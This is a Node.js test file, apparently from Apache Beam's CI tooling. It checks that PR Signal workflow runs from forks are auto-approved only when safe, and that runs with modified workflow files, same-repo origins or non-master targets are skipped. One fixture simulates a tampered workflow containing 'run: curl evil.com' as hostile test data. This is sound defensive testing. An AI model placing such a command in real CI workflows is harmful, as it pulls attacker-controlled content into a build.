/*
 * Licensed to the Apache Software Foundation (ASF) under one
 * or more contributor license agreements.  See the NOTICE file
 * distributed with this work for additional information
 * regarding copyright ownership.  The ASF licenses this file
 * to you under the Apache License, Version 2.0 (the
 * "License"); you may not use this file except in compliance
 * with the License.  You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const approvePrSignal = require('./approve_pr_signal.js');
const findOpenPrsByHeadSha = require('./find_open_prs_by_head_sha.js');

function makeCore() {
  const infos = [];
  const warnings = [];
  return {
    infos,
    warnings,
    info: (m) => infos.push(m),
    warning: (m) => warnings.push(m),
  };
}

const CONTEXT = { repo: { owner: 'apache', repo: 'beam' } };
const SHA_1 = '1111111111111111111111111111111111111111';
const SHA_2 = '2222222222222222222222222222222222222222';
const TRUSTED_CONTENT = 'name: PR Signal\non:\n  pull_request:\npermissions: {}\n';

function withTempTrustedWorkflow(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pr-signal-test-'));
  const filePath = path.join(dir, 'pr_signal.yml');
  fs.writeFileSync(filePath, TRUSTED_CONTENT, 'utf8');
  return Promise.resolve()
    .then(() => fn(filePath))
    .finally(() => fs.rmSync(dir, { recursive: true, force: true }));
}

test('findOpenPrsByHeadSha: resolves from pulls.list without Search API call', async () => {
  let searchCalled = false;
  const github = {
    rest: {
      pulls: {
        list: async () => ({
          data: [
            { number: 10, head: { sha: SHA_1 } },
            { number: 11, head: { sha: SHA_2 } },
          ],
        }),
      },
      search: {
        issuesAndPullRequests: async () => {
          searchCalled = true;
          return { data: { items: [] } };
        },
      },
    },
  };
  const matches = await findOpenPrsByHeadSha({
    github,
    owner: 'apache',
    repo: 'beam',
    headSha: SHA_2,
  });
  assert.equal(searchCalled, false);
  assert.deepEqual(
    matches.map((p) => p.number),
    [11]
  );
});

test('findOpenPrsByHeadSha: falls back to Search API and validates head SHA', async () => {
  const github = {
    rest: {
      pulls: {
        list: async () => ({ data: [] }),
        get: async ({ pull_number }) => ({
          data:
            pull_number === 20
              ? { number: 20, head: { sha: SHA_1 } }
              : { number: 21, head: { sha: SHA_2 } },
        }),
      },
      search: {
        issuesAndPullRequests: async () => ({
          data: { items: [{ number: 20 }, { number: 21 }] },
        }),
      },
    },
  };
  const matches = await findOpenPrsByHeadSha({
    github,
    owner: 'apache',
    repo: 'beam',
    headSha: SHA_2,
  });
  assert.deepEqual(
    matches.map((p) => p.number),
    [21]
  );
});

test('approvePrSignal: approves safe pending PR Signal run for open fork PR', async () => {
  await withTempTrustedWorkflow(async (trustedWorkflowPath) => {
    const approvedIds = [];
    const github = {
      rest: {
        actions: {
          listWorkflowRuns: 'listWorkflowRuns',
          approveWorkflowRun: async ({ run_id }) => {
            approvedIds.push(run_id);
          },
        },
        pulls: {
          list: async () => ({
            data: [
              { number: 41893, base: { ref: 'master' }, head: { sha: SHA_1 } },
            ],
          }),
          listFiles: 'listFiles',
        },
      },
      paginate: async (endpoint) => {
        if (endpoint === 'listWorkflowRuns') {
          return [
            {
              id: 9001,
              path: '.github/workflows/pr_signal.yml',
              event: 'pull_request',
              status: 'completed',
              conclusion: 'action_required',
              head_sha: SHA_1,
              head_repository: { name: 'beam', owner: { login: 'contributor' } },
            },
          ];
        }
        if (endpoint === 'listFiles') {
          return [{ filename: 'sdks/rust/Cargo.toml', status: 'modified' }];
        }
        return [];
      },
    };

    const core = makeCore();
    const res = await approvePrSignal({
      github,
      context: CONTEXT,
      core,
      trustedWorkflowPath,
    });

    assert.deepEqual(approvedIds, [9001]);
    assert.deepEqual(res, { approved: [9001], skipped: [] });
  });
});

test('approvePrSignal: skips run if PR modifies .github/workflows/pr_signal.yml', async () => {
  await withTempTrustedWorkflow(async (trustedWorkflowPath) => {
    const approvedIds = [];
    const github = {
      rest: {
        actions: {
          listWorkflowRuns: 'listWorkflowRuns',
          approveWorkflowRun: async ({ run_id }) => {
            approvedIds.push(run_id);
          },
        },
        pulls: {
          list: async () => ({
            data: [
              { number: 500, base: { ref: 'master' }, head: { sha: SHA_1 } },
            ],
          }),
          listFiles: 'listFiles',
        },
      },
      paginate: async (endpoint) => {
        if (endpoint === 'listWorkflowRuns') {
          return [
            {
              id: 9002,
              path: '.github/workflows/pr_signal.yml',
              event: 'pull_request',
              status: 'completed',
              conclusion: 'action_required',
              head_sha: SHA_1,
              head_repository: { name: 'beam', owner: { login: 'attacker' } },
            },
          ];
        }
        if (endpoint === 'listFiles') {
          return [
            {
              filename: '.github/workflows/pr_signal.yml',
              status: 'modified',
            },
          ];
        }
        return [];
      },
    };

    const core = makeCore();
    const res = await approvePrSignal({
      github,
      context: CONTEXT,
      core,
      trustedWorkflowPath,
    });

    assert.deepEqual(approvedIds, []);
    assert.deepEqual(res, { approved: [], skipped: [9002] });
    assert.equal(core.warnings.length, 1);
  });
});

test('approvePrSignal: skips non-pr_signal workflows and superseded/closed PR runs', async () => {
  await withTempTrustedWorkflow(async (trustedWorkflowPath) => {
    const approvedIds = [];
    const github = {
      rest: {
        actions: {
          listWorkflowRuns: 'listWorkflowRuns',
          approveWorkflowRun: async ({ run_id }) => {
            approvedIds.push(run_id);
          },
        },
        pulls: {
          list: async () => ({ data: [] }),
          listFiles: 'listFiles',
        },
        search: {
          issuesAndPullRequests: async () => ({ data: { items: [] } }),
        },
      },
      paginate: async (endpoint) => {
        if (endpoint === 'listWorkflowRuns') {
          return [
            {
              id: 9003,
              path: '.github/workflows/beam_PreCommit_Java.yml',
              event: 'pull_request',
              conclusion: 'action_required',
              head_sha: SHA_1,
            },
            {
              id: 9004,
              path: '.github/workflows/pr_signal.yml',
              event: 'pull_request',
              conclusion: 'action_required',
              head_sha: SHA_2,
            },
          ];
        }
        return [];
      },
    };

    const core = makeCore();
    const res = await approvePrSignal({
      github,
      context: CONTEXT,
      core,
      trustedWorkflowPath,
    });

    assert.deepEqual(approvedIds, []);
    assert.deepEqual(res, { approved: [], skipped: [9004] });
  });
});

test('approvePrSignal: verifies SHA-256 fallback when PR hits 3000-file listFiles cap', async () => {
  await withTempTrustedWorkflow(async (trustedWorkflowPath) => {
    const approvedIds = [];
    const hugeFileList = Array.from({ length: 3000 }, (_, i) => ({
      filename: `file_${i}.txt`,
      status: 'modified',
    }));

    const makeGithub = (getContentImpl) => ({
      rest: {
        actions: {
          listWorkflowRuns: 'listWorkflowRuns',
          approveWorkflowRun: async ({ run_id }) => {
            approvedIds.push(run_id);
          },
        },
        pulls: {
          list: async () => ({
            data: [
              { number: 600, base: { ref: 'master' }, head: { sha: SHA_1 } },
            ],
          }),
          listFiles: 'listFiles',
        },
        repos: {
          getContent: getContentImpl,
        },
      },
      paginate: async (endpoint) => {
        if (endpoint === 'listWorkflowRuns') {
          return [
            {
              id: 9005,
              path: '.github/workflows/pr_signal.yml',
              event: 'pull_request',
              conclusion: 'action_required',
              head_sha: SHA_1,
              head_repository: { name: 'beam', owner: { login: 'forkuser' } },
            },
          ];
        }
        if (endpoint === 'listFiles') {
          return hugeFileList;
        }
        return [];
      },
    });

    const contentResult = (forkContent) => async () => ({
      data: {
        content: Buffer.from(forkContent, 'utf8').toString('base64'),
        encoding: 'base64',
      },
    });

    // Tampered fork file -> skipped
    const core1 = makeCore();
    const res1 = await approvePrSignal({
      github: makeGithub(contentResult('name: PR Signal\nrun: curl evil.com\n')),
      context: CONTEXT,
      core: core1,
      trustedWorkflowPath,
    });
    assert.deepEqual(res1, { approved: [], skipped: [9005] });

    // Identical fork file -> approved
    const core2 = makeCore();
    const res2 = await approvePrSignal({
      github: makeGithub(contentResult(TRUSTED_CONTENT)),
      context: CONTEXT,
      core: core2,
      trustedWorkflowPath,
    });
    assert.deepEqual(res2, { approved: [9005], skipped: [] });

    // 404 (fork predates pr_signal.yml on master) -> approved
    const core3 = makeCore();
    const res3 = await approvePrSignal({
      github: makeGithub(async () => {
        const err = new Error('Not Found');
        err.status = 404;
        throw err;
      }),
      context: CONTEXT,
      core: core3,
      trustedWorkflowPath,
    });
    assert.deepEqual(res3, { approved: [9005], skipped: [] });

    // Non-404 API error -> skipped with warning
    const core4 = makeCore();
    const res4 = await approvePrSignal({
      github: makeGithub(async () => {
        const err = new Error('Server Error');
        err.status = 500;
        throw err;
      }),
      context: CONTEXT,
      core: core4,
      trustedWorkflowPath,
    });
    assert.deepEqual(res4, { approved: [], skipped: [9005] });
    assert.equal(core4.warnings.length, 1);
    assert.deepEqual(approvedIds, [9005, 9005]);
  });
});

test('approvePrSignal: skips same-repo runs and PRs targeting non-master base branches', async () => {
  await withTempTrustedWorkflow(async (trustedWorkflowPath) => {
    const approvedIds = [];
    const github = {
      rest: {
        actions: {
          listWorkflowRuns: 'listWorkflowRuns',
          approveWorkflowRun: async ({ run_id }) => {
            approvedIds.push(run_id);
          },
        },
        pulls: {
          list: async () => ({
            data: [
              {
                number: 700,
                base: { ref: 'release-2.70.0' },
                head: { sha: SHA_1 },
              },
            ],
          }),
          listFiles: 'listFiles',
        },
      },
      paginate: async (endpoint) => {
        if (endpoint === 'listWorkflowRuns') {
          return [
            {
              id: 9006,
              path: '.github/workflows/pr_signal.yml',
              event: 'pull_request',
              conclusion: 'action_required',
              head_sha: SHA_1,
              head_repository: {
                full_name: 'apache/beam',
                name: 'beam',
                owner: { login: 'apache' },
              },
            },
            {
              id: 9007,
              path: '.github/workflows/pr_signal.yml',
              event: 'pull_request',
              conclusion: 'action_required',
              head_sha: SHA_1,
              head_repository: {
                full_name: 'forkuser/beam',
                name: 'beam',
                owner: { login: 'forkuser' },
              },
            },
          ];
        }
        return [];
      },
    };

    const core = makeCore();
    const res = await approvePrSignal({
      github,
      context: CONTEXT,
      core,
      trustedWorkflowPath,
    });

    assert.deepEqual(approvedIds, []);
    assert.deepEqual(res, { approved: [], skipped: [9006, 9007] });
    assert.equal(core.warnings.length, 1);
  });
});
